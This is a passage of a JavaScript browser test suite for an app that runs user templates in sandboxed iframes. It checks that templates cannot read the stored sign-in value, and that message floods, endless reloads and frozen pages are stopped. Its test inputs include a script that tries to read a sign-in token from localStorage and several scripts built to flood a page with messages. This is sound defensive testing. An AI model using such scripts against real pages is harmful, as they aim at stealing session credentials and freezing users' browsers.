      const page = await showing(file(`try { window.got = localStorage.getItem("keelboard.sign-in"); } catch { window.got = "nothing"; }`));
      await page.until("the template runs", isRunning("one"));
      const alone = await browser.open(await page.get(`${cardOf("one")}.stage.frame.src`), { beside: page });
      await alone.load();
      await alone.until("its script has run", "window.got");
      assert.equal(await alone.get("window.got + self.origin"), "nothingnull");
      return page;
    },

    async "a template that talks without end is stopped, and one that froze the page isn't started again by itself"() {
      const loops = file(`setInterval(() => { for (let n = 0; n < 500; n++) parent.postMessage({ keelboard: 1, answer: { choice: "a" } }, "*"); }, 50)`);
      const page = await showing(loops);
      await page.until("it is stopped", `${stageText("one")}.includes("never stops talking to the page")`);
      const [one] = await until("its agent hears", async () => (await (await agentAt(page)).asks()).filter(({ problems }) => problems));
      assert.match(one.problems.seen[0].what, /more than 1,000 messages/);
      await page.close();
      // The page has no use for these, and each of them costs it as much.
      const burst = (to) => `for (let n = 0; n < 500; n++) ${to}.postMessage("x", "*");`;
      const put = (script, onload = "") => `document.body.append(Object.assign(document.createElement("iframe"), { srcdoc: ${JSON.stringify(`<script>${script}</script>`).replaceAll("</", "<\\/")}, onload() { ${onload} } }));`;
      for (const [what, script] of Object.entries({
        "without the page's mark": `setInterval(() => { ${burst("parent")} }, 50)`,
        "from a frame inside it": put(`setInterval(() => { ${burst("top")} }, 50)`),
        "from frames inside it that are gone at once": `setInterval(() => { ${put(burst("top"), "this.remove()")} }, 50)`,
      })) {
        const other = await showing(file(script));
        await other.until(`it is stopped, ${what}`, `${stageText("one")}.includes("never stops talking to the page")`);
        await other.close();
      }
      // What a frame says that no template has made stops none, and neither does what another one has left behind.
      await fresh({ templates: { mine: file("") } });
      await push("one", { template: "mine", data: {}, files: [{ name: "a.png", url: await board("blob", { type: "image/png", bytes: [1] }) }] });
      await push("two", { template: "mine", data: {} });
      const both = await openTab();
      await load(both);
      const open = async (id, on) => {
        await both.get(`${cardOf(id)}.expanded === ${on} || ${cardOf(id)}.toggle(${on})`);
        if (on) await both.until(`${id} runs`, isRunning(id));
      };
      const sendFrom = (source) => both.get(`for (let n = 0; n < 1500; n++) dispatchEvent(new MessageEvent("message", { source: ${source}, origin: "null", data: "x" }))`);
      await open("two", false);
      await open("one", true);
      await both.get(`window.stranger = document.body.appendChild(document.createElement("iframe")).contentWindow; 0`);
      await sendFrom("stranger");
      assert.equal(await both.get(isRunning("one")), true, "it was stopped for a frame that isn't its own");
      await open("two", true);
      await open("two", false);
      // One of our own beside it changes nothing in that.
      await both.get(`${cardOf("one")}.gallery.restart()`);
      await both.until("its files show", `${cardOf("one")}.gallery.ready`);
      await sendFrom("null");
      assert.equal(await both.get(isRunning("one")), true, "it was stopped for what another one has left");
      // Behind another tab it goes on, and so does the count of a second and a half.
      const countHidden = `{ const { stage } = ${cardOf("one")}; Object.defineProperty(document, "hidden", { value: true, configurable: true }); stage.heardNow = 900; stage.ping(); delete document.hidden; stage.heardNow }`;
      assert.equal(await both.get(countHidden), 0, "it is counted on for as long as the tab is hidden");
      await both.close();

      // Loaded anew without end, each time with a new count of messages.
      const reloads = (after) => file(`addEventListener("load", () => setTimeout(() => parent.postMessage({ keelboard: 1, deaf: true }, "*"), ${after}))`);
      const slow = await showing(reloads(600));
      await slow.get(`${cardOf("one")}.stage.restarts = 26`);
      // What the owner does elsewhere meanwhile is no reason to go on.
      await slow.press("ArrowDown");
      await slow.until("it is stopped, however long it takes", `${stageText("one")}.includes("never stops talking to the page")`);
      await slow.close();
      // An owner whose presses the page can't tell from others only presses again.
      const again = await showing(BEDS());
      await again.until("the template runs", isRunning("one"));
      await again.get(`${cardOf("one")}.stage.isPressed = () => false`);
      for (let presses = 0; presses < 8; presses++) {
        await again.until("it is there again", isRunning("one"));
        await pressIn(again, await browser.frameIn(again), "one", "#north");
        await seconds(0.1);
      }
      await again.until("it goes on", isRunning("one"));
      await again.close();
      const anew = await showing(reloads(0));
      await anew.until("it is stopped", `${stageText("one")}.includes("never stops talking to the page")`);
      const [told] = await until("its agent hears", async () => (await (await agentAt(anew)).asks()).filter(({ problems }) => problems));
      assert.match(told.problems.seen[0].what, /loaded anew more than 30 times/);
      await anew.close();

      // What a page leaves that froze: its note, some seconds old.
      const page2 = await showing(BEDS());
      await page2.until("the template runs", isRunning("one"));
      const [[name]] = await page2.get(`Object.entries(JSON.parse(localStorage.getItem("keelboard.running")))`);
      await page2.get(`${cardOf("one")}.toggle(false)`);
      assert.equal(await page2.get(`localStorage.getItem("keelboard.running")`), "{}", "the note stays after it was stopped");
      await page2.get(`localStorage.setItem("keelboard.running", JSON.stringify({ [${JSON.stringify(name)}]: Date.now() - 4000 }))`);
      await page2.get(`${cardOf("one")}.toggle(true)`);
      await page2.until("it isn't started", `${stageText("one")}.includes("so it wasn't started again")`);
      assert.equal(await page2.get(`document.querySelectorAll(".frame").length`), 0);
      await page2.get(`${part("one", "stage")}.querySelector("button").click()`);
      await page2.until("it runs once the owner says so", isRunning("one"));
      return page2;
    },

    async "what goes wrong later, or was wanted from another address, is a line below a template that goes on"() {
      const script = `document.querySelector("button").onclick = () => { new Image().src = "https://example.invalid/a.png"; ask.data.none.at; };`;
      const page = await showing(file(script, "<button>Go</button>"));
      await page.until("the template runs", isRunning("one"));
      await pressIn(page, await browser.frameIn(page), "one", "button");
      await page.until("both are told", `${stageText("one")}.includes("Error in the template: TypeError") && ${stageText("one")}.includes("https://example.invalid/a.png")`);
      assert.equal(await page.get(isRunning("one")), true);
      // The board was started anew meanwhile, so the key is gone. The next opening gets another one.
      await board("stop");
      await board("start");
      await page.get(`${cardOf("one")}.toggle(false)`);
      await page.get(`${cardOf("one")}.toggle(true)`);
      await page.until("it runs again", isRunning("one"));
      return page;
    },
  };
}
